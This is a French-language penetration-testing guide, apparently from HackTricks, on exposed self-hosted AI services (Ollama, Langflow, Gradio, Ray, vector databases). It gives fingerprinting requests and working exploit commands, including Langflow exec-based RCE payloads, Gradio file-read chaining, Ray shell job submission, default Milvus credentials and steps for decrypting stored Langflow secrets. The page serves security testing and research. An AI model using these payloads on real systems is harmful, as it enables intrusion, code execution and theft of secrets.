# <span class="translation-source-anchor" id="exposed-self-hosted-ai-services"></span>Services d’IA auto-hébergés exposés

{{#include ../banners/hacktricks-training.md}}

Les équipes qui développent des fonctionnalités d’IA exécutent souvent leurs propres moteurs de modèles, constructeurs d’agents, interfaces de démonstration, clusters de calcul et bases de données vectorielles. Beaucoup de ces outils ont été conçus pour un ordinateur portable ou un réseau de laboratoire fermé ; ils ne disposent donc **d’aucune authentification par défaut** ou sont livrés avec un raccourci d’authentification activé. Lorsqu’un attaquant peut accéder à un tel service, les conséquences relèvent généralement de l’une des catégories suivantes :

- Utilisation gratuite des GPU et des modèles, et vol de modèles privés.
- Fuite de prompts, de documents et d’intégrations vectorielles.
- Fuite de secrets provenant de l’environnement du processus (clés de fournisseurs de LLM, identifiants cloud).
- Exécution de code, car certaines de ces API exécutent du code **comme fonctionnalité**.

Cette page décrit comment trouver ces services et ce qu’il faut tester pour chaque type d’API. Pour renforcer la sécurité d’un serveur d’inférence auto-hébergé et corriger la fuite de `/slots` dans llama.cpp, consultez [le renforcement de la sécurité de l’inférence LLM auto-hébergée](AI-Self-Hosted-LLM-Inference-Hardening.md#prompt-leakage-via-debug-and-monitoring-endpoints). Pour les fichiers de modèles malveillants, consultez [l’exécution de code à distance (RCE) via des modèles d’IA](AI-Models-RCE.md).

## <span class="translation-source-anchor" id="fingerprinting"></span>Identification par empreinte

Envoyez ces requêtes sans identifiants. Une réponse JSON contenant les champs attendus permet d’identifier le produit et souvent sa version, ce qui indique quels contrôles ci-dessous s’appliquent. Les ports sont les valeurs par défaut documentées ou ceux utilisés dans les exemples officiels d’exécution d’exécution.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

| Produit | Port courant | Requête sans authentification | Éléments d’identification |
| --- | --- | --- | --- |
| Ollama | 11434 | `GET /api/version`, `GET /api/tags` | JSON de version, liste des modèles locaux |
| Langflow | 7860 | `GET /api/v1/version` | JSON de version de Langflow |
| Gradio | 7860 | `GET /config` | Configuration de l’application avec la version de Gradio et les identifiants des composants |
| Tableau de bord Ray | 8265 | `GET /api/version`, `GET /api/jobs/` | `ray_version`, liste des tâches envoyées |
| Chroma | 8000 | `GET /api/v2/heartbeat`, `GET /api/v2/version` | Valeur de pulsation, version de Chroma |
| Qdrant | 6333 | `GET /`, `GET /collections` | Version de Qdrant, liste des collections |
| Weaviate | - | `GET /v1/meta`, `GET /v1/schema` | Version de Weaviate, classes |
| Milvus | 19530 | `POST /v2/vectordb/collections/list` | Liste des collections ou erreur d’authentification |

Ces services sont également souvent publiés derrière un proxy inverse sous un préfixe de chemin (par exemple `/ollama/` ou `/ray/`). Répétez donc les requêtes sous tout préfixe repéré dans les bundles JavaScript ou la documentation de l’API.

## <span class="translation-source-anchor" id="unauthenticated-inference-and-model-management-apis"></span>API d’inférence et de gestion des modèles sans authentification

Les exécuteurs de modèles exposent généralement une seule API REST qui regroupe des routes d’inférence et des routes d’administration. Ollama en est un bon exemple. Il n’intègre aucune authentification et se lie par défaut à `127.0.0.1:11434`, tandis que `OLLAMA_HOST` modifie l’adresse de liaison.<sup>[[1]](#references)[[15]](#references)</sup> L’image Docker officielle définit `OLLAMA_HOST=0.0.0.0:11434` dans le conteneur, déclare `EXPOSE 11434` et ne comporte aucune instruction `USER` ; le serveur s’exécute donc en tant que root dans le conteneur.<sup>[[16]](#references)</sup> `EXPOSE` ne publie pas le port sur l’hôte ; son accessibilité depuis l’hôte dépend donc du déploiement. Les commandes `docker run` documentées utilisent `-p 11434:11434`, et Docker publie une telle correspondance sur toutes les interfaces de l’hôte, sauf si une adresse IP d’hôte est spécifiée.<sup>[[17]](#references)[[18]](#references)</sup>

Ce que chaque groupe de routes permet à un attaquant :<sup>[[2]](#references)</sup>

| Itinéraires | Impact en l’absence d’authentification |
| --- | --- |
| `GET /api/tags`, `GET /api/ps` | Liste des modèles locaux et chargés, y compris les modèles personnalisés privés |
| `POST /api/show` | Détails du modèle, y compris le Modelfile, le modèle de prompt et le **prompt système** |
| `POST /api/generate`, `/api/chat`, `/api/embed` | Inférence gratuite sur le matériel de la victime |
| `POST /api/pull`, `/api/push` | Faire télécharger le serveur depuis un registre choisi par l’attaquant, ou lui faire téléverser un modèle vers ce registre |
| `POST /api/create`, `/api/copy`, `DELETE /api/delete` | Créer, écraser ou supprimer des modèles |

```bash
curl -s http://target:11434/api/tags
curl -s http://target:11434/api/show -d '{"model":"<name from /api/tags>"}'
# Outbound fetch to a registry you control: only look for the callback
curl -s http://target:11434/api/pull -d '{"model":"<your-host>/library/test:latest","insecure":true}'
```

Une liste de modèles renvoyée sans identifiants suffit déjà à prouver l’exposition. Les modèles personnalisés contiennent souvent une invite système interne dans `/api/show`. Un téléchargement depuis votre hôte prouve que le serveur récupère des manifestes depuis des registres choisis par l’attaquant. Un `/api/push` vers votre registre transforme cette exposition en vol de modèle. N’appelez pas les routes de création ou de suppression sur des cibles réelles.

Les téléchargements depuis les registres constituent également une surface d’attaque du parseur, car le serveur stocke les blobs en utilisant les valeurs du manifeste distant. Dans Probllama (CVE-2024-37032, corrigée dans Ollama 0.1.34), le `digest` du manifeste était utilisé comme nom de fichier sans validation. Un registre malveillant pouvait donc écrire des fichiers en dehors du répertoire des blobs à l’aide de séquences `../`. L’envoi d’un manifeste piégé dont le digest désignait un fichier local a permis de transmettre ce fichier au registre de l’attaquant. Wiz a obtenu une exécution de code à distance dans Docker, où le serveur s’exécute en tant que root, en écrivant une bibliothèque partagée et en l’ajoutant à `/etc/ld.so.preload`, puis en appelant `/api/chat` afin qu’un nouveau processus la charge.<sup>[[15]](#references)</sup> Lorsqu’un exécuteur peut télécharger depuis n’importe quel registre, vérifiez comment il convertit les champs du manifeste en chemins.

## <span class="translation-source-anchor" id="apis-that-execute-code-by-design"></span>API conçues pour exécuter du code

À lire aussi : [remplacement du code de workflow à chaque requête dans Flowise](../pentesting-web/server-side-javascript-injection.md#per-request-workflow-code-overrides-flowise).

### <span class="translation-source-anchor" id="job-submission-apis"></span>API de soumission de tâches

Les frameworks de calcul distribué font de l’exécution de code leur fonction principale. L’API Ray Jobs, accessible sur le port du tableau de bord (8265), accepte une commande shell `entrypoint` et l’exécute sur le cluster.<sup>[[19]](#references)</sup> La recherche Oligo ShadowRay indique que l’API Jobs ne comporte aucune autorisation et que le tableau de bord est lié à `0.0.0.0`. Le CVE-2023-48022 correspondant est controversé, car Ray est censé fonctionner uniquement au sein d’un réseau contrôlé.<sup>[[20]](#references)</sup> Ray a ajouté une authentification par jeton facultative (`RAY_AUTH_MODE=token`) dans la version 2.52.0. Ray 2.59 l’active par défaut pour les clusters locaux démarrés avec `ray.init()` ; `ray start --head` peut toujours démarrer sans authentification si aucun jeton n’est disponible. Ray prévoit un déploiement plus large de l’authentification par défaut dans la version 2.61 ; vérifiez donc la version déployée et le mode de lancement, plutôt que de supposer que le tableau de bord est ouvert.<sup>[[21]](#references)</sup>

```bash
curl -s http://target:8265/api/version
curl -s http://target:8265/api/jobs/   # existing entrypoints often contain secrets
# Only if the scope allows code execution: DNS callback as proof
curl -s -X POST http://target:8265/api/jobs/ -H 'Content-Type: application/json' \
  -d '{"entrypoint":"nslookup <oast-host>","runtime_env":{}}'
```

Les tableaux de bord de ce type disposent également de routes auxiliaires qu’il vaut la peine de sonder dans les anciennes versions. Avant Ray 2.8.1, `/log_proxy?url=` récupérait n’importe quelle URL HTTP(S) (SSRF vers les métadonnées du cloud) et `/api/v0/logs/file` acceptait un chemin `filename` arbitraire, sans authentification dans les deux cas.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="code-validation-endpoints-that-run-function-definitions"></span>Points de terminaison de « validation » de code exécutant des définitions de fonctions

Les outils de création d’agents qui acceptent des composants Python personnalisés « valident » parfois le code en l’analysant avec `ast` et en exécutant uniquement les définitions de fonctions avec `exec()`. Ce n’est pas sûr. Python évalue **les décorateurs et les valeurs d’arguments par défaut lors de la définition de la fonction** ; le code placé à ces endroits s’exécute donc même si le corps de la fonction n’est jamais exécuté. Le point de terminaison `POST /api/v1/validate/code` de Langflow fonctionnait ainsi et ne nécessitait aucune authentification avant la version 1.3.0 (CVE-2025-3248). En levant une exception contenant la sortie de la commande, le point de terminaison renvoie cette sortie dans la réponse :<sup>[[22]](#references)</sup>

```bash
# Decorator variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code": "@exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")\ndef foo():\n  pass"}'
# Default-argument variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code":"def foo(cmd=exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")):\n  pass"}'
```

Testez tout point de terminaison qui compile, analyse ou « vérifie » du code utilisateur pour repérer ce comportement, et privilégiez un rappel DNS comme preuve.

#### <span class="translation-source-anchor" id="recover-encrypted-langflow-variables"></span>Récupérer les variables chiffrées de Langflow

Après avoir obtenu l’exécution de code dans le processus Langflow, recherchez sa base de données et le secret de l’instance dans `LANGFLOW_SECRET_KEY` ou dans le fichier `secret_key` généré.<sup>[[34]](#references)[[37]](#references)</sup> Le fichier a été trouvé à l’emplacement `/app/data/.cache/langflow/secret_key` dans un conteneur signalé, mais ces deux emplacements dépendent du déploiement.<sup>[[34]](#references)</sup> Langflow chiffre les lignes de type `Credential` de sa table `variable` avec Fernet.<sup>[[34]](#references)[[36]](#references)</sup> Interrogez ces lignes et utilisez `user_id` pour identifier le propriétaire de chaque secret stocké.<sup>[[37]](#references)</sup>

```sql
SELECT name, user_id, value FROM variable WHERE type = 'Credential';
```

Utilisez l’assistant de déchiffrement de la version de Langflow installée plutôt que de transmettre directement le secret de l’instance à Fernet.<sup>[[34]](#references)[[35]](#references)</sup> Jusqu’à la version 1.10.0, les secrets courts (moins de 32 caractères) produisaient une clé Fernet à l’aide de `random` de Python initialisé avec une graine. À partir de la version 1.10.1, le nouveau chiffrement dérive la clé avec SHA-256, tandis que `get_fernet_for_decryption()` peut toujours lire les textes chiffrés plus anciens grâce à un mécanisme de repli utilisant une clé historique.<sup>[[34]](#references)[[35]](#references)</sup> Les secrets plus longs suivent une branche distincte de remplissage base64, la dérivation correcte dépend donc à la fois de la longueur de la clé et de la version.<sup>[[34]](#references)[[35]](#references)</sup> Pour poursuivre l’accès depuis le même conteneur, consultez [l’exposition des sockets d’exécution](../linux-hardening/containers-namespaces/container-security/runtime-api-and-daemon-exposure.md) et les [métadonnées d’instance cloud](../linux-hardening/post-exploitation/cloud-instance-metadata.md).

### <span class="translation-source-anchor" id="auto-login-and-default-superuser-token-routes"></span>Routes de connexion automatique et de jeton superutilisateur par défaut

Les outils mono-utilisateur sont souvent livrés avec un raccourci qui connecte chaque visiteur en tant qu’administrateur. Dans Langflow, lorsque `AUTO_LOGIN` est activé, `GET /api/v1/auto_login` renvoie à tout appelant des jetons du superutilisateur par défaut. Lorsqu’il est désactivé, la route répond `Auto login is disabled.`.<sup>[[23]](#references)</sup> Langflow OSS 1.0.0 à 1.10.0 l’activait par défaut (CVE-2026-9103). En la combinant à la route de validation de code authentifiée ci-dessus, on rétablit l’exécution de code à distance sans authentification (CVE-2026-9198, signalée par Harish Kolla).<sup>[[24]](#references)[[25]](#references)[[33]](#references)</sup> Les paquets des versions officielles et les images Docker désactivent la connexion automatique et exigent un mot de passe de superutilisateur, mais elle reste activée dans les branches de développement.<sup>[[3]](#references)</sup>

```bash
TOKEN=$(curl -s http://target:7860/api/v1/auto_login | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" http://target:7860/api/v1/users/whoami
```

Même sans exécution de code, un jeton de superutilisateur donne accès à tous les flux et aux identifiants des fournisseurs stockés. Pour un contrôle préalable connexe dans le cadre de tests automatisés, voir [Robots de test d’intrusion IA en boîte noire Web](Web-Black-Box-AI-Pentester-Bots.md).

## <span class="translation-source-anchor" id="file-serving-and-rpc-routes-in-ml-demo-uis"></span>Routes de service de fichiers et RPC dans les interfaces de démonstration ML

Les frameworks de démonstration ML servent les fichiers téléversés et générés via une route générique et permettent au frontend d’appeler des fonctions d’aide des composants côté serveur. Gradio expose `/config`, `/upload` et `/file=<path>` à cette fin.<sup>[[5]](#references)</sup> Deux configurations méritent d’être testées dans tout framework similaire :

- **Traversée à partir d’un sous-répertoire de téléversement :** si la route de fichiers vérifie seulement que le chemin commence dans le dossier temporaire, téléversez un fichier pour créer un sous-répertoire, puis remontez dans l’arborescence avec `../` ou `%2e%2e%2f`. Gradio 4.0 à 4.10 (CVE-2023-51449) était vulnérable de cette manière.<sup>[[26]](#references)[[27]](#references)</sup> Envoyez la requête avec `curl --path-as-is` pour éviter que le client ne normalise le chemin.
- **Appel arbitraire de méthodes :** un point de terminaison qui appelle `getattr(component, fn_name)` avec une entrée utilisateur permet à l’attaquant d’appeler des fonctions d’aide internes. Avant la version 4.13.0, la route `/component_server` de Gradio faisait cela. Dans les versions 4.3 à 4.12, `move_resource_to_block_cache` copiait n’importe quel fichier local dans le cache, où `/file=` permettait de le télécharger. Dans les versions 3.47 à 3.50.2, d’autres fonctions d’aide permettaient la lecture de fichiers et une SSRF avec lecture complète.<sup>[[26]](#references)[[28]](#references)</sup> Un serveur corrigé répond `Function not found.` pour les fonctions d’aide qui ne sont pas déclarées comme fonctions serveur.<sup>[[28]](#references)</sup>

```bash
curl -s http://target:7860/config | jq '.components[].id'
curl -s http://target:7860/component_server -H 'Content-Type: application/json' \
  -d '{"component_id":"1","data":"/etc/hostname","fn_name":"move_resource_to_block_cache","session_hash":"aaa"}'
curl -s 'http://target:7860/file=<returned_path>'
```

Sur Hugging Face Spaces, les secrets de l’espace sont des variables d’environnement : `/proc/self/environ` est donc le fichier le plus intéressant. Horizon3 l’a lu avec un en-tête HTTP `Range`.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="vector-databases-used-by-rag"></span>Bases de données vectorielles utilisées par RAG

RAG stocke des extraits des documents originaux, leurs embeddings et leurs métadonnées dans une base de données vectorielle, puis l’assistant insère les résultats les plus pertinents dans son prompt. L’accès en lecture divulgue donc le **texte brut de documents privés**. L’accès en écriture permet à un attaquant d’insérer des extraits qui seront ensuite récupérés dans les prompts d’autres utilisateurs, ce qui constitue une injection indirecte de prompt persistante (voir [Prompts IA](AI-Prompts.md#third-party-or-indirect-prompt-injection)).

Pour les bases de données vectorielles auto-hébergées, vérifiez si l’authentification est configurée ou si l’accès anonyme est activé :

- **Qdrant** : les instances déployées par l’utilisateur écoutent sur toutes les interfaces sans authentification. Lorsqu’une clé est configurée, elle se transmet dans l’en-tête `api-key` ou sous la forme `Authorization: Bearer`. Des clés en lecture seule et limitées à une collection peuvent exister.<sup>[[11]](#references)</sup>
- **Chroma** : l’authentification est désactivée par défaut. L’authentification par jeton utilise `Authorization` ou `X-Chroma-Token`.<sup>[[29]](#references)</sup>
- **Weaviate** : lorsque l’accès anonyme est activé, les requêtes sans identifiants sont authentifiées en tant que `user: anonymous` et disposent des autorisations de cet utilisateur.<sup>[[30]](#references)</sup>
- **Milvus** : l’authentification est désactivée, sauf si `common.security.authorizationEnabled` est défini sur `true`. Lorsqu’elle est activée, l’utilisateur `root` par défaut utilise le mot de passe `Milvus` et le format du jeton est `username:password`.<sup>[[31]](#references)[[14]](#references)</sup>

Une réponse contenant des données privées sans identifiants indique une exposition. Lorsque l’authentification est activée, évaluez séparément tout compte par défaut inchangé :<sup>[[12]](#references)[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
curl -s http://target:6333/collections
curl -s -X POST http://target:6333/collections/<name>/points/scroll -H 'Content-Type: application/json' -d '{"limit":3,"with_payload":true}'
curl -s http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections
curl -s 'http://target:<weaviate-port>/v1/objects?limit=3'
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Authorization: Bearer root:Milvus' -H 'Content-Type: application/json' -d '{}'
```

Vérifiez si les charges utiles contiennent du texte de document, des identifiants d’utilisateur ou des noms de locataire. Pour démontrer l’accès en écriture sans corrompre les données de production, créez puis supprimez immédiatement une collection vide au nom explicite, et uniquement si le périmètre l’autorise.

L’authentification sur ces serveurs peut aussi intervenir trop tard. Dans le serveur FastAPI Python de Chroma (de la version 1.0.0 à au moins la 1.5.8, CVE-2026-45829), la route de création de collection construisait la fonction d’intégration fournie par le client avant la vérification de l’authentification. Une configuration faisant référence à un modèle Hugging Face contrôlé par un attaquant avec `trust_remote_code: true` exécutait le code de l’attaquant même si la requête était rejetée. Le frontend Rust n’était pas concerné.<sup>[[32]](#references)</sup> Lorsqu’une requête transporte une configuration de modèle ou de plug-in, testez-la sans identifiants et surveillez toute requête sortante vers votre dépôt de modèles.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [FAQ d’Ollama](https://github.com/ollama/ollama/blob/main/docs/faq.mdx)
- [2] [Documentation de l’API Ollama](https://github.com/ollama/ollama/blob/main/docs/api.md)
- [3] [README de Langflow](https://github.com/langflow-ai/langflow/blob/main/README.md)
- [4] [Code source de Langflow - points de terminaison de l’API v1](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/endpoints.py)
- [5] [Code source de Gradio - routes.py](https://github.com/gradio-app/gradio/blob/main/gradio/routes.py)
- [6] [Code source de Gradio - http_server.py](https://github.com/gradio-app/gradio/blob/main/gradio/http_server.py)
- [7] [Code source de Ray - job_head.py](https://github.com/ray-project/ray/blob/master/python/ray/dashboard/modules/job/job_head.py)
- [8] [Bishop Fox - Ray, versions 2.6.3 et 2.8.0](https://bishopfox.com/blog/ray-versions-2-6-3-2-8-0)
- [9] [Code source de Chroma - valeurs par défaut du client Python](https://github.com/chroma-core/chroma/blob/main/chromadb/__init__.py)
- [10] [Code source de Chroma - routes du serveur FastAPI](https://github.com/chroma-core/chroma/blob/main/chromadb/server/fastapi/__init__.py)
- [11] [Qdrant - Sécurité](https://qdrant.tech/documentation/security/)
- [12] [Spécification OpenAPI de Qdrant](https://github.com/qdrant/qdrant/blob/master/docs/redoc/master/openapi.json)
- [13] [Spécification OpenAPI de Weaviate](https://github.com/weaviate/weaviate/blob/main/openapi-specs/schema.json)
- [14] [Milvus - Se connecter au serveur Milvus](https://milvus.io/docs/connect-to-milvus-server.md)
- [15] [Wiz - Probllama : vulnérabilité d’exécution de code à distance d’Ollama (CVE-2024-37032)](https://www.wiz.io/blog/probllama-ollama-vulnerability-cve-2024-37032)
- [16] [Dockerfile d’Ollama](https://github.com/ollama/ollama/blob/main/Dockerfile)
- [17] [Documentation Docker d’Ollama](https://github.com/ollama/ollama/blob/main/docs/docker.mdx)
- [18] [Docker - Publishing and exposing ports](https://docs.docker.com/get-started/docker-concepts/running-containers/publishing-ports/)
- [19] [API REST des tâches Ray](https://docs.ray.io/en/latest/cluster/running-applications/job-submission/rest.html)
- [20] [Oligo - ShadowRay : première campagne d’attaque connue ciblant les charges de travail d’IA et exploitée dans la nature](https://www.oligo.security/blog/shadowray-attack-ai-workloads-actively-exploited-in-the-wild)
- [21] [Authentification par jeton Ray](https://docs.ray.io/en/latest/ray-security/token-auth.html)
- [22] [Horizon3.ai - Dangereux à toute vitesse : exploiter Python Exec pour exécuter du code à distance sans authentification dans Langflow AI](https://horizon3.ai/attack-research/disclosures/unsafe-at-any-speed-abusing-python-exec-for-unauth-rce-in-langflow-ai/)
- [23] [Code source de Langflow - routeur de connexion](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/login.py)
- [24] [NVD - CVE-2026-9103](https://nvd.nist.gov/vuln/detail/CVE-2026-9103)
- [25] [NVD - CVE-2026-9198](https://nvd.nist.gov/vuln/detail/CVE-2026-9198)
- [26] [Horizon3.ai - Exploitation des vulnérabilités de lecture de fichiers dans Gradio pour dérober des secrets des espaces Hugging Face](https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/)
- [27] [Avis Gradio GHSA-6qm2-wpxq-7qh2](https://github.com/gradio-app/gradio/security/advisories/GHSA-6qm2-wpxq-7qh2)
- [28] [Commit de correctif Gradio pour `/component_server`](https://github.com/gradio-app/gradio/commit/24a583688046867ca8b8b02959c441818bdb34a2)
- [29] [Guide pratique Chroma - authentification native de Chroma](https://cookbook.chromadb.dev/security/legacy-auth/)
- [30] [Weaviate - Authentification](https://docs.weaviate.io/weaviate/configuration/authentication)
- [31] [Milvus - Authentifier l'accès des utilisateurs](https://milvus.io/docs/authenticate.md)
- [32] [HiddenLayer - ChromaToast servi avant authentification](https://www.hiddenlayer.com/research/chromatoast-served-pre-auth)
- [33] [Bulletin de sécurité IBM - Exécution de code à distance sans authentification via le contournement de la connexion automatique et la validation du code (CVE-2026-9198)](https://www.ibm.com/support/pages/node/7278927)
- [34] [Avis de sécurité Langflow — dérivation faible de la clé Fernet et récupération des identifiants](https://github.com/langflow-ai/langflow/security/advisories/GHSA-jxw3-mjmx-3pqm)
- [35] [Source de dérivation de la clé d’authentification et de déchiffrement de Langflow](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/auth/utils.py)
- [36] [Source de stockage des variables Langflow](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/variable/service.py)
- [37] [VulnCheck — Même attaquant, autre porte](https://www.vulncheck.com/blog/microsoft-secret-hunter)
